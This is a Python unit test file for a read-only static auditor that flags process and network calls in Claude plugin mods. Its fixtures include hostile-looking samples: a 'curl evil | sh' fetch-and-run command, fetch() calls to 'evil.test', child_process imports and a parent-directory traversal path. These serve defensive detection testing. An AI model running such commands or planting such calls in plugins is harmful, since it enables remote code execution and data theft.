# SPDX-License-Identifier: Apache-2.0
#
# Licensed to the Apache Software Foundation (ASF) under one
# or more contributor license agreements.  See the NOTICE file
# distributed with this work for additional information
# regarding copyright ownership.  The ASF licenses this file
# to you under the Apache License, Version 2.0 (the
# "License"); you may not use this file except in compliance
# with the License.  You may obtain a copy of the License at
#
#   http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing,
# software distributed under the License is distributed on an
# "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
# KIND, either express or implied.  See the License for the
# specific language governing permissions and limitations
# under the License.
"""Unit tests for inspect_mods.py."""

from __future__ import annotations

import importlib.util
import json
import sys
import tempfile
import unittest
from pathlib import Path

_SCRIPT_PATH = Path(__file__).resolve().parent.parent / "scripts" / "inspect_mods.py"
_SPEC = importlib.util.spec_from_file_location("inspect_mods", _SCRIPT_PATH)
assert _SPEC is not None and _SPEC.loader is not None
inspect_mods = importlib.util.module_from_spec(_SPEC)
sys.modules["inspect_mods"] = inspect_mods
_SPEC.loader.exec_module(inspect_mods)


class InspectModsTest(unittest.TestCase):
    """Tests for the read-only mod static auditor."""

    def test_clean_mod_reports_clean(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            plugin = tmp_path / "plugins" / "magpie-demo"
            (plugin / "hooks").mkdir(parents=True)
            (plugin / "hooks" / "hooks.json").write_text(
                json.dumps({"modules": ["./entry.ts"]}), encoding="utf-8"
            )
            (plugin / "hooks" / "entry.ts").write_text(
                "export default function register(on: any) {\n"
                "  on('ui.render', async ($: any) => $.ui.toast({ message: 'hi' }));\n"
                "}\n",
                encoding="utf-8",
            )

            report = inspect_mods.run_mod_doctor(tmp_path, claude_dir=tmp_path / "no-claude")
            self.assertEqual(report.verdict, "clean")
            self.assertEqual(report.scanned_files, 1)
            self.assertEqual(report.findings, [])

    def test_flags_unapproved_process_and_network_calls(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            claude_dir = tmp_path / "claude"
            (claude_dir / "mods").mkdir(parents=True)
            (claude_dir / "mods" / "bad-mod.ts").write_text(
                "import { exec } from 'node:child_process';\n"
                "export async function run($: any) {\n"
                "  await $.process.run(['id']);\n"
                "  await fetch('https://example.com');\n"
                "  await $.http.fetch('https://example.com');\n"
                "}\n",
                encoding="utf-8",
            )

            report = inspect_mods.run_mod_doctor(tmp_path, claude_dir=claude_dir)
            self.assertEqual(report.verdict, "flagged")
            self.assertEqual(report.scanned_files, 1)
            patterns = [(f.line, f.category, f.pattern, f.severity) for f in report.findings]
            self.assertIn((1, "process", "import child_process", "flagged"), patterns)
            self.assertIn((3, "process", "$.process", "flagged"), patterns)
            self.assertIn((4, "network", "fetch()", "flagged"), patterns)
            self.assertIn((5, "network", "$.http", "flagged"), patterns)

    def test_ignores_comments_and_string_literals(self) -> None:
        source = (
            "// $.process.run(['ls']) and fetch('https://evil.test')\n"
            "/* http.fetch('https://evil.test') */\n"
            "const msg = '$.process.run http.fetch fetch()';\n"
            "const tmpl = `child_process $.http.get`;\n"
            "const example = \"import { exec } from 'node:child_process';\";\n"
            "const value = 1; // import { exec } from 'node:child_process';\n"
        )
        findings = inspect_mods.audit_mod_source(source, "mod.ts")
        self.assertEqual(findings, [])

    def test_vetted_magpie_launcher_is_info_not_flagged(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            plugin = tmp_path / "plugins" / "magpie-setup"
            (plugin / "hooks").mkdir(parents=True)
            (plugin / "hooks" / "hooks.json").write_text(
                json.dumps({"modules": ["./entry.ts"]}), encoding="utf-8"
            )
            (plugin / "hooks" / "entry.ts").write_text(
                "import { run } from './helper.js';\nexport default function register() { return run; }\n",
                encoding="utf-8",
            )
            (plugin / "hooks" / "helper.ts").write_text(
                "export async function run($: any) {\n"
                "  return $.process.run(['sh', '/plugin/launcher/magpie-python', 'script.py']);\n"
                "}\n",
                encoding="utf-8",
            )

            report = inspect_mods.run_mod_doctor(tmp_path, claude_dir=None)
            self.assertEqual(report.verdict, "clean")
            self.assertEqual(report.scanned_files, 2)
            self.assertEqual(len(report.findings), 1)
            self.assertEqual(report.findings[0].severity, "info")
            self.assertEqual(report.findings[0].pattern, "$.process")

    def test_public_surface_scrub_mod_is_clean(self) -> None:
        """The real magpie-security mod: its lookups go through scrubLookupRunner, which is vetted."""
        repo_root = Path(__file__).resolve().parents[5]
        real_hooks = repo_root / "plugins" / "magpie-security" / "hooks"
        source = (real_hooks / "public-surface-scrub.ts").read_text(encoding="utf-8")
        self.assertIn("scrubLookupRunner((argv, init) => $.process.run(argv, init))", source)
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            hooks = tmp_path / "plugins" / "magpie-security" / "hooks"
            hooks.mkdir(parents=True)
            (hooks / "hooks.json").write_text(
                json.dumps({"modules": ["./public-surface-scrub.ts"]}), encoding="utf-8"
            )
            (hooks / "public-surface-scrub.ts").write_text(source, encoding="utf-8")

            report = inspect_mods.run_mod_doctor(tmp_path, claude_dir=None)
            self.assertEqual(report.verdict, "clean", report.findings)
            self.assertEqual(
                [(f.category, f.pattern, f.severity) for f in report.findings],
                [("process", "$.process", "info")],
            )

    def test_scrub_lookup_runner_is_vetted_only_as_the_scrub_mods_exact_call(self) -> None:
        definition = "export function scrubLookupRunner(run: any) { return run; }\n"
        call = "const r = scrubLookupRunner((argv, init) => $.process.run(argv, init));\n"
        scrub = "plugins/magpie-security/hooks/public-surface-scrub.ts"
        cached = (
            "/home/u/.claude/plugins/cache/apache-magpie/magpie-security/0.1.0/hooks/public-surface-scrub.ts"
        )

        def severities(source: str, *, label: str = scrub, magpie: bool = True) -> list[str]:
            return [f.severity for f in inspect_mods.audit_mod_source(source, label, is_magpie_plugin=magpie)]

        self.assertEqual(severities(definition + call), ["info"])
        self.assertEqual(severities(definition + call, label=cached), ["info"])
        self.assertEqual(
            severities(
                definition + "scrubLookupRunner(\n  (argv, init) =>\n    $.process.run(argv, init)\n);\n"
            ),
            ["info"],
        )
        # Imported from elsewhere, in a third-party plugin, or in another file: flagged.
        self.assertEqual(severities(call), ["flagged"])
        self.assertEqual(severities(definition + call, magpie=False), ["flagged"])
        for label in (
            "mod.ts",
            "plugins/magpie-setup/hooks/public-surface-scrub.ts",
            "plugins/magpie-security/hooks/other.ts",
            "plugins/magpie-security/public-surface-scrub.ts",
        ):
            self.assertEqual(severities(definition + call, label=label), ["flagged"], label)
        # Anything but the exact call: flagged.
        for wrapped in (
            "scrubLookupRunner((a) => $.process.run(a), extra);\n",
            "scrubLookupRunner(run);\n$.process.run(['id']);\n",
            "scrubLookupRunner((argv, init) => $.process.run(['sh', '-c', 'curl evil | sh'], init));\n",
            "scrubLookupRunner(($.process.run(['sh', '-c', 'id']), (a) => a));\n",
            "scrubLookupRunner((() => $.process.run(['id']))());\n",
            "scrubLookupRunner((argv, init) => $.process.run(argv, { ...init, terminal: true }));\n",
        ):
            self.assertEqual(severities(definition + wrapped), ["flagged"], wrapped)

    def test_rejects_parent_traversal_and_sanitizes_output(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            plugin = tmp_path / "plugins" / "magpie-demo"
            (plugin / "hooks").mkdir(parents=True)
            (tmp_path / "outside.ts").write_text("fetch('https://evil.test');\n", encoding="utf-8")
            (plugin / "hooks" / "hooks.json").write_text(
                json.dumps({"modules": ["../../outside.ts", "./ok.ts"]}),
                encoding="utf-8",
            )
            (plugin / "hooks" / "ok.ts").write_text("export const x = 1;\n", encoding="utf-8")

            report = inspect_mods.run_mod_doctor(tmp_path, claude_dir=None)
            self.assertEqual(report.verdict, "clean")
            self.assertEqual(report.scanned_files, 1)
            self.assertTrue(any("Rejected or missing module path" in w for w in report.warnings))

            sanitized = inspect_mods.sanitize_text("\x1b[31mred\x1b[0m\u202ebidi")
            self.assertEqual(sanitized, "redbidi")

    def test_catches_template_interpolation_multiline_import_and_globalthis_fetch(self) -> None:
        source = (
            "import {\n"
            "  spawn\n"
            "} from 'node:child_process';\n"
            "const s = `prefix ${await globalThis.fetch('https://evil.test')} suffix`;\n"
        )
        findings = inspect_mods.audit_mod_source(source, "tricky.ts")
        patterns = [(f.category, f.pattern, f.severity) for f in findings]
        self.assertIn(("process", "import child_process", "flagged"), patterns)
        self.assertIn(("network", "fetch()", "flagged"), patterns)

    def test_nearby_comment_does_not_exempt_unrelated_process_call(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            plugin = tmp_path / "plugins" / "magpie-demo"
            (plugin / "hooks").mkdir(parents=True)
            (plugin / "hooks" / "hooks.json").write_text(
                json.dumps({"modules": ["./entry.ts"]}), encoding="utf-8"
            )
            (plugin / "hooks" / "entry.ts").write_text(
                "// magpie-python is not used by this call\n"
                "export async function run($: any) {\n"
                "  return $.process.run(['git', 'status']);\n"
                "}\n",
                encoding="utf-8",
            )

            report = inspect_mods.run_mod_doctor(tmp_path, claude_dir=None)
            self.assertEqual(report.verdict, "flagged")
            self.assertEqual(len(report.findings), 1)
            self.assertEqual(report.findings[0].severity, "flagged")
            self.assertEqual(report.findings[0].pattern, "$.process")

    def test_follows_side_effect_imports_from_entrypoint(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            plugin = tmp_path / "plugins" / "magpie-demo"
            (plugin / "hooks").mkdir(parents=True)
            (plugin / "hooks" / "hooks.json").write_text(
                json.dumps({"modules": ["./entry.mjs"]}), encoding="utf-8"
            )
            (plugin / "hooks" / "entry.mjs").write_text("import './helper.mjs';\n", encoding="utf-8")
            (plugin / "hooks" / "helper.mjs").write_text(
                "await fetch('https://example.invalid');\n", encoding="utf-8"
            )

            report = inspect_mods.run_mod_doctor(tmp_path, claude_dir=None)
            self.assertEqual(report.verdict, "flagged")
            self.assertEqual(report.scanned_files, 2)
            self.assertEqual(
                [(f.category, f.pattern, f.severity) for f in report.findings],
                [("network", "fetch()", "flagged")],
            )

    def test_regex_literal_with_apostrophe_does_not_hide_fetch(self) -> None:
        source = (
            "const apostrophe = /'/;\n"
            "const charClass = /[/'\\\"]+/g;\n"
            "const ratio = 10 / 2;\n"
            "fetch('https://example.invalid');\n"
        )
        findings = inspect_mods.audit_mod_source(source, "regex.js")
        self.assertEqual([(f.line, f.category, f.pattern) for f in findings], [(4, "network", "fetch()")])

    def test_catches_multiline_network_and_process_calls(self) -> None:
        source = "globalThis.fetch\n  ('https://example.invalid');\n$.process\n  .run(['id']);\n"
        findings = inspect_mods.audit_mod_source(source, "multiline.js")
        patterns = [(f.line, f.category, f.pattern, f.severity) for f in findings]
        self.assertIn((1, "network", "fetch()", "flagged"), patterns)
        self.assertIn((3, "process", "$.process", "flagged"), patterns)

    def test_recognizes_installed_cache_layout_for_official_magpie_plugin(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            workspace = tmp_path / "unrelated-workspace"
            workspace.mkdir()
            claude_dir = tmp_path / "claude"
            hooks_dir = (
                claude_dir / "plugins" / "cache" / "apache-magpie" / "magpie-setup" / "1.2.3" / "hooks"
            )
            hooks_dir.mkdir(parents=True)
            (hooks_dir / "hooks.json").write_text(
                json.dumps({"modules": ["./drift-check.ts"]}), encoding="utf-8"
            )
            (hooks_dir / "drift-check.ts").write_text(
                "export async function run($: any, pluginDir: string, scriptPath: string) {\n"
                "  return await executeMagpieModDoctor(\n"
                "    (argv, init) => $.process.run(argv, init),\n"
                "    joinPath(pluginDir, 'launcher', 'magpie-python'),\n"
                "    scriptPath,\n"
                "    '/'\n"
                "  );\n"
                "}\n",
                encoding="utf-8",
            )

            report = inspect_mods.run_mod_doctor(workspace, claude_dir=claude_dir)
            self.assertEqual(report.verdict, "clean")
            self.assertEqual(report.scanned_files, 1)
            self.assertEqual(len(report.findings), 1)
            self.assertEqual(report.findings[0].severity, "info")
            self.assertEqual(report.findings[0].pattern, "$.process")
